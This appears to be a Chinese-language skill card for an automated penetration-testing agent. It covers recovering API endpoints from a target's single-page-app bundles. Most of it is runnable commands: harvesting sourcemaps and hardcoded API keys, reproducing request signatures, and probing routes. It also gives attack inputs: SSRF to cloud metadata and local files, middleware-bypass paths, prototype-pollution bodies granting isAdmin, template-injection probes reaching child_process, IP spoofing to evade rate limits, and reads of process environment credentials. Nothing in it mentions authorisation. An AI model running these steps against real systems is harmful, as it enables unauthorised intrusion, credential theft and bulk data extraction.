---
name: js-spa-api-contract
aliases: ["打开就是白屏", "全是js看不到接口", "把前端包还原成接口清单", "baseURL在哪找", "前端加密怎么破"]
description: >-
  目标首页白屏、满屏 webpack/vite 产物、或能下到 sourcemap 时加载：把前端包还原成「路由表 + 接口清单 + 鉴权头 + 硬编码 key 与签名算法」。触发语：「白屏」「全是 JS」「webpack」「sourcemap」「接口在哪」「前端加密怎么破」「找到 baseURL」「后台是 SPA」。
  产出：契约表（方法 | 路径 | 参数名 | 鉴权头 | 实测状态码 | 证据文件），每条端点到过一次真后端。
group: recon
chain_stage: ① 资产与接口测绘·前端契约
absorbed:
  - api-surface-recon
  - api-contract-mining
  - admin-spa-auth-mining
version: 1.0.0
---

# 前端 SPA → API 契约

## 一、触发信号

- 首页 `200` 但 body 只有一个 `<div id="app">` 加几个 `<script>`；出现 `umi`、`ant-design-pro`、`__vite__mapDeps`、`webpackChunk`、`static/js/main.<hash>.js`。
- 全站任意路径都回 `200` 且同字节（historyApiFallback），目录爆破全军覆没。
- 能下到 `.js.map`，或响应头里有 `SourceMap: /xxx.js.map`。
- 「前端把参数加密了」「登录密码算了个 sign」「接口签名怎么复现」。

现场侧：

| 观测 | 取值 | 指向 |
|---|---|---|
| `index.html` 里的 `script src` | `static/js/main.<hash>.js` | webpack 构建 |
| 入口 chunk 尾部 | `__vite__mapDeps` | vite 构建，chunk 清单白送 |
| `umi.<hash>.js` / `pon-admin-build` | 命中 | umi/antd 后台 |
| `.js.map` 可下 | `200` + `{"version":3` | 整份源码可还原 |
| 任意路径回同一段 HTML | 同 body hash | fallback，端点判定要改判据 |

## 二、判据

| 档 | 门槛 |
|---|---|
| `contract-confirmed` | 端点四要素齐（方法 + 路径 + 参数名 + 鉴权头），且**至少一条被真后端响应过**：`401`（缺 token）/`405`（方法不对）/`422`（字段缺）都算命中 |
| `contract-unverified` | 只有路径字符串，方法或参数名缺一项，未实测 |
| `contract-hint` | 只有 `baseURL`、只有打包器名、只有前端路由（`/login` 这类 SPA 路径） |
| `false-positive` | catch-all 的 `200` 同字节、前端路由当接口、`assets/*.js` 这类静态名当端点、`405` 只是因为反代拒绝该方法、注释掉的死代码 |

硬门槛：**只有「不同的响应」才是命中证据**。每个探针里塞一个故意非法的字符（或非法方法），body 与基线**字节级不同**才说明请求到了真路由；全变体同字节 = 该探针没有鉴别力，结论作废。

## 三、命令

```bash
U="https://<TARGET>"; OUT="$HOME/eng/$(date -u +%Y%m%d)/spa"; mkdir -p "$OUT/js"; cd "$OUT"
```

### 3.1 入口与 chunk 清单

```bash
curl -sk "$U/" -o index.html
grep -oE '(src|href)="[^"]+\.(js|css)"' index.html | cut -d'"' -f2 | sort -u | tee entry.txt
# vite：入口 chunk 第一行就点名全部懒加载页面
grep -oE '__vite__mapDeps=\(.{0,4000}' <(curl -sk "$U/$(head -1 entry.txt | sed 's|^/||')") | grep -oE 'assets/[A-Za-z0-9_.-]+\.js' | sort -u > chunks.txt
# webpack：从 runtime 里抓 chunk 映射（数字 id → hash）；入口包一起下
for f in $(grep -E '\.js$' entry.txt); do curl -sk "$U/$(echo "$f" | sed 's|^/||')" -o "js/$(basename "$f")"; done
grep -ohE '(static/js/)?[0-9]+\.[0-9a-f]{8,20}\.chunk\.js' js/*.js | sort -u >> chunks.txt
sort -u chunks.txt -o chunks.txt; wc -l chunks.txt
```

### 3.2 下载全部 chunk（先按文件名读业务地图）

```bash
while read -r c; do n="js/$(basename "$c")"; [ -s "$n" ] || curl -sk "$U/${c#/}" -o "$n"; done < chunks.txt
# 文件名本身就是地图：user-*/finance-*/agent-*/vip* 直接指出先读哪个
ls -S js/ | head -20
# 必须查 gzip 没带 Content-Encoding 的坑：文件头是 1f 8b 才是原始压缩流
for f in js/*.js; do h=$(head -c2 "$f" | od -An -tx1 | tr -d ' \n'); [ "$h" = "1f8b" ] && gunzip -c "$f" > "$f.dec" && mv "$f.dec" "$f"; done
```

### 3.3 sourcemap 还原

```bash
# 找 map：① 响应头 ② 文件尾注释 ③ 直接猜 .map
curl -skI "$U/static/js/main.js" | grep -i sourcemap
tail -c 200 js/main.js | grep -oE 'sourceMappingURL=[^ */]+'
for f in js/*.js; do [ -f "$f.map" ] || curl -sf "$U/${f#js/}.map" -o "$f.map"; done
# 整站还原（sourcemapper 会顺着 map 里的 sourcesContent 落出源码树）
pip install sourcemapper
python3 -m sourcemapper -url "$U/static/js/main.js" -output restored
ls restored | head; grep -rlE '(password|secret|token)' restored | head -20
```

### 3.4 路由表与接口清单

```bash
# 路由（前端页面）
grep -ohE 'path:"/[A-Za-z0-9_/{}:.-]+"' js/*.js restored/* -r 2>/dev/null | sort -u > routes.txt
# 接口：抓 wrapper 调用（最有效的一条，路径就是第一个参数）
grep -ohE '\.(get|post|put|patch|delete)\(\s*"([A-Za-z][A-Za-z0-9_/{}.-]{2,80})"' js/*.js \
  | sed -E 's/.*\.(get|post|put|patch|delete)\(\s*"([^"]+)".*/\1\t\2/' | sort -u > api.tsv
# 带上下文再抓一遍（前 170 字符里有方法、参数与字段顺序）
python3 - <<'PY'
import re,glob,json
out={}
for f in glob.glob('js/*.js'):
    s=open(f,encoding='utf-8',errors='ignore').read()
    for m in re.finditer(r'["\'`](/(?:api|admin|app|v[0-9])/[A-Za-z0-9_/{}.:-]{2,80})["\'`]',s):
        out.setdefault(m.group(1), s[max(0,m.start()-170):m.start()][-170:])
print('\n'.join(f'{k}\t{v}' for k,v in sorted(out.items())))
PY
```

### 3.5 baseURL 与固定头

```bash
grep -ohE 'https?://[A-Za-z0-9._:-]+' js/*.js | sort -u | grep -viE 'w3\.org|schema\.org|goo\.gl' | tee hosts.txt
grep -ohE '(baseURL|BASE_URL|API_BASE|apiBase|VITE_[A-Z_]+|server)\s*[:=]\s*["'"'"'][^"'"'"']+' js/*.js | sort -u
grep -ohE 'headers\s*:\s*\{[^}]{0,200}' js/*.js | head -20
grep -ohE '(X-[A-Za-z-]+|[Aa]uthorization|[Aa]pi-[Kk]ey|[Ss]ign|[Tt]imestamp)' js/*.js | sort | uniq -c | sort -rn | head -15
```

### 3.6 硬编码 key 与签名算法

```bash
grep -ohE '(AKIA[0-9A-Z]{16}|AIza[0-9A-Za-z_-]{35}|sk-[A-Za-z0-9]{20,}|ghp_[A-Za-z0-9]{36}|xox[baprs]-[0-9A-Za-z-]{10,}|eyJ[A-Za-z0-9_-]{20,}\.[A-Za-z0-9_-]{10,})' js/*.js | sort -u
grep -ohE '(CryptoJS\.[A-Za-z0-9.]+|JSEncrypt|forge\.|md5\(|sha256\(|HmacSHA(1|256|512))' js/*.js | sort | uniq -c | sort -rn
# 签名函数的邻域：盐、拼接顺序、时间戳字段名
grep -ohE '(sign|signature|salt|nonce)[^;{}]{0,140}' js/*.js | sort -u | head -40
```

```python
# 签名复现骨架（顺序与盐从上面的邻域里抄，别猜）
import hmac, hashlib, time
def sign(params: dict, secret: str) -> str:
    q = "&".join(f"{k}={params[k]}" for k in sorted(params))
    return hmac.new(secret.encode(), q.encode(), hashlib.sha256).hexdigest()
```

### 3.7 用 405/422 当路由 oracle

```bash
for p in $(cut -f2 api.tsv | sort -u); do for m in GET POST PUT PATCH; do
  c=$(curl -sk -o /dev/null -w '%{http_code}' -X "$m" "$U$p"); [ "$c" != "404" ] && printf '%-6s %-40s %s\n' "$m" "$p" "$c"
done; done | tee oracle.txt
```

### 补充：hunt-nextjs 的可执行细节

**Next.js 的契约比普通 SPA 更好拿：构建 id + `/_next/data/` 直接把服务端 props 当 JSON 送出来**

```bash
BUILD_ID=$(curl -s "https://<TARGET>/" | grep -Eo '"buildId":"\K[^"]+'); echo "$BUILD_ID"
curl -sI "https://<TARGET>/" | grep -i 'x-powered-by\|x-nextjs'
curl -s "https://<TARGET>/_next/static/chunks/framework-*.js" | grep -Eo '"next":"[^"]+"'     # 版本 → 对 CVE
# 预渲染 JSON（SSG/ISR 的 props 全在里面）
curl -s "https://<TARGET>/_next/data/$BUILD_ID/profile.json"
for ID in 1 2 3 100 1000; do curl -s "https://<TARGET>/_next/data/$BUILD_ID/users/$ID.json" | head -3; done
# __NEXT_DATA__ 里的 props（页面级就带服务端字段）
curl -s "https://<TARGET>/dashboard" | python3 -c "import sys,re,json;m=re.search(r'<script id=\"__NEXT_DATA__\"[^>]*>(.*?)</script>',sys.stdin.read(),re.S);print(json.dumps(json.loads(m.group(1)).get('props',{}),indent=2) if m else 'not found')"
# NEXT_PUBLIC_* 全部烘进客户端包
curl -s "https://<TARGET>/_next/static/chunks/pages/_app.js" | grep -oE "NEXT_PUBLIC_[A-Z_]+['\"]?\s*[:=]\s*['\"]?[^'\"& ]+"
```

- **middleware 的 matcher 常排除静态路径**，于是 `/_next/data/`、`/_next/static/` 成了绕过面（同一份数据换个前缀就免鉴权）：`/admin/dashboard` 200 之后，再试 `/_next/data/<ID>/admin/dashboard.json`、`/_next/static/../admin/dashboard`、`/%5Fnext/data/<ID>/admin/users.json`、`/_next/data/<ID>/..%2Fadmin%2Fusers.json`。
- **`/_next/image?url=&w=&q=` 是 SSRF 面**：先打 `http://169.254.169.254/latest/meta-data/`、`file:///etc/passwd`、`http://127.0.0.1:6379/`；判据必须靠 **OOB 唯一子域回调**（Interactsh/Collaborator），返回 200 或一张错误图都不算（那是 optimizer 的常规拒绝）。
- **Server Actions** 的 action id 在 HTML/bundle 里（`"action":"<hex>"`、`$$ACTION_`、`createActionURL`）；用 `Next-Action: <id>` + multipart 直接调，看无会话时是否仍执行业务写操作。
- **ISR 缓存投毒**要先证明「进了缓存键并被别的客户端读到」：唯一 marker + 干净 URL 重取 + 看 `x-nextjs-cache`/`age`；`/api/revalidate?secret=` 这类按需重验证端点也顺手试一遍。
- dev-only 端点（`/__nextjs_original-stack-frame`、`/__nextjs_launch-editor`）在**生产返回 404 是正常**，别当成"被过滤"；只有误跑 `next dev` 时才是有价值的读文件面。
- sourcemap 猜测路径：`/_next/static/chunks/pages/index.js.map`、`/_next/static/chunks/main.js.map`。

### 补充：hunt-nodejs 的可执行细节

**Node/Express 指纹与「依赖清单」这一层产出（对 CVE 最快的入口）**

```bash
curl -sI "https://<TARGET>/" | grep -i 'x-powered-by\|express'
curl -s "https://<TARGET>/package.json"; curl -s "https://<TARGET>/package-lock.json"
curl -s "https://<TARGET>/node_modules/.package-lock.json"
curl -s "https://<TARGET>/nonexistent-xyz" | grep -i 'node\|express\|cannot GET'   # 错误栈带 .js 路径 = Node
```

`package-lock.json` 拿到的是**精确版本树**，比 grep bundle 更准；配上 `x-powered-by` 就能定 Express 版本。

**原型污染（原语）与其确认方式**

```bash
curl -s -X POST "https://<TARGET>/api/merge" -H 'Content-Type: application/json' -d '{"__proto__":{"polluted":"yes"}}'
curl -s -X POST "https://<TARGET>/api/settings" -H 'Content-Type: application/json' -d '{"constructor":{"prototype":{"isAdmin":true}}}'
curl -s "https://<TARGET>/api/search?__proto__[polluted]=yes&query=test"          # qs 风格
curl -s "https://<TARGET>/api/data?constructor[prototype][admin]=1"
curl -s "https://<TARGET>/api/me" | grep -i 'polluted\|isAdmin'                   # 后续请求回显被污染键才算成立
```

到 RCE 的三个 sink（细节归 `ssti` / `deserialization-java` 那一侧）：`child_process` 的 `shell`/`NODE_OPTIONS` 污染、lodash `sourceURL`（CVE-2021-23337）、EJS `outputFunctionName`。**污染本身只是原语**，没有 gadget 不作 Critical。

**Express `trust proxy` 被打开时 `X-Forwarded-For` 就是身份**：`app.set('trust proxy', true)` 且未校验 → `X-Forwarded-For: 127.0.0.1` 打管理面、轮换 `1.2.3.N` 绕 IP 限速（判据：轮换后 429 消失，关掉轮换 429 重现）。

**模板引擎在合约里的痕迹**：`/api/render`、`/api/template`、`/api/convert`、`/api/exec`、`/api/ping`、`/api/scan` 这类端点出现在接口清单里就顺手测 `<%= 7*7 %>`（EJS，回 49 即成）、Pug `- var x = root.process`、Handlebars 的构造链；`process.mainModule.require("child_process")` 是通用取值。

**文件面**：`?path=/proc/self/environ`、`/proc/self/cmdline`、`/proc/self/cwd`（Node 应用里这些常直接可读，env 里有 DB/对象存储凭据）；Express `res.sendFile`/`require(userPath)` 的穿越归 `lfi-rfi-deep`。

### 补充：api-param-name-discovery 的可执行细节

> 源卡 `hermes-skills/security/api-param-name-discovery/SKILL.md`（20974 B）已并入本卡；以下是从该卡命令面提炼的可执行细节。

**核心技术 5: 用「已知字段/校验文案」当锚点，反查整个表单状态对象**

```bash
# 已知字段 → 整个初始化对象(minified 单行必须带 .{n} 上下文)
grep -oP '\{[^{}]{0,80}contactPhone[^{}]{0,300}\}' bundle.js
grep -oP '.{300}contactPhone:""' bundle.js | head -3

# 校验文案反查: 先 grep 中文报错原文, 再往前后读字段名/v-model
grep -oP '.{150}请输入2-40位中文姓名.{250}' bundle.js
```


## 四、升级路径

| 拿到什么 | 下一步 | 交给谁 |
|---|---|---|
| 端点全集 + 大批 `401` | 账号面与鉴权口径 | `auth-oracle-enum` |
| 无鉴权的 admin 端点 | 纵向越权 | `bfla-vertical` |
| 带 `id`/`userId` 参数 | 越权遍历 | `idor-bola` |
| 列表/翻页/导出接口 | 批量落库 | `api-bulk-dump` |
| JWT（`eyJ...`）与刷新逻辑 | 令牌面 | `jwt-abuse` |
| 签名算法 + 盐还原成功 | 伪造请求 | `payment-integrity` / `session-token-lifecycle` |
| sourcemap 还原出源码 | 代码审计 | `phase-gate` → 源码审计卡 |
| 后端是 Spring 且 `v3/api-docs` 存在 | 文档差分 | `api-docs-delta` |
| 整站只有挑战页 | 拦截层 | `waf-id-baseline` |

## 五、常见假阴性

1. **只 grep 入口 chunk**：vite 的入口常只有几十 KB、完全不含 `path:` 与业务接口，据此得出「这个 SPA 没有 API」是错的。先按 `__vite__mapDeps` / chunk 映射把异步 chunk 全下。
2. **把 bundle 当文本存导致乱码**：服务端发 gzip 但漏了 `Content-Encoding` 时，按 UTF-8 解码会把 `1f 8b` 改写成 `1f ef bf bd`，整份流不可恢复，grep 全空。先 `head -c2 | od -An -tx1` 查头。
3. **只用路径形状正则**：压缩后的 SPA 用 wrapper 式调用 `get("nation/save")`，路径不是 `/api` 开头。要抓 `.(get|post|put|delete)("…")` 这一族。
4. **catch-all 200 让每个路径都「存在」**：不给探针加非法字符做差分，就会写出满屏假端点。判据是「body 与基线字节不同」。
5. **`.map` 404 就放弃**：map 可能被 MIME 或 Referer 拦；补 `-H 'Referer: <同域页面>'`、`-H 'X-Requested-With: XMLHttpRequest'`，或试 `?v=1`、`%2e`、大小写变体。
6. **只看客户端那套包**：同一个平台的客户端、后台、代理面板是三套独立部署，各自的 `baseURL` 不同；后台指向的 API 主机常是 DNS 里从没出现过的。

## 六、清理与留痕

- 每个 chunk 存原始字节 + `.sha256`；还原出的源码树单独放 `restored/`，报告只引用文件路径与行号。
- 契约表统一字段：`方法 | 路径 | 参数名 | 鉴权头 | 实测状态码 | 证据文件`，一行一条端点，`api.tsv` 就是它的中间态。
- 签名复现要把「原始 JS 片段」与「Python 复现」两段一起留档，并用错误签名做一条阴性对照（服务端必须拒绝），否则不算复现成功。
- 硬编码 key 落盘时打码后 4 位，原文只进本机凭据库，不进报告与日志。
- 收工删 `index.html`、`*.map` 之外的临时文件；`js/` 目录压成一个包归档。

## 七、与相邻卡的分工

- `content-discovery`：负责找入口与目录；本卡接手「整站同字节 200 / 白屏 SPA」的场景。
- `mobile-apk-contract`：移动端包里的同一份契约归它；两端对不上时以服务端实测为准。
- `api-docs-delta`：本卡产出端点清单，文档差分归它。
- `admin-panel-gate`：本卡给出登录接口与加密流程，登录闸与账号面归它。
- `waf-id-baseline`：整站只有挑战页时先转它，识别完再回来拉包。
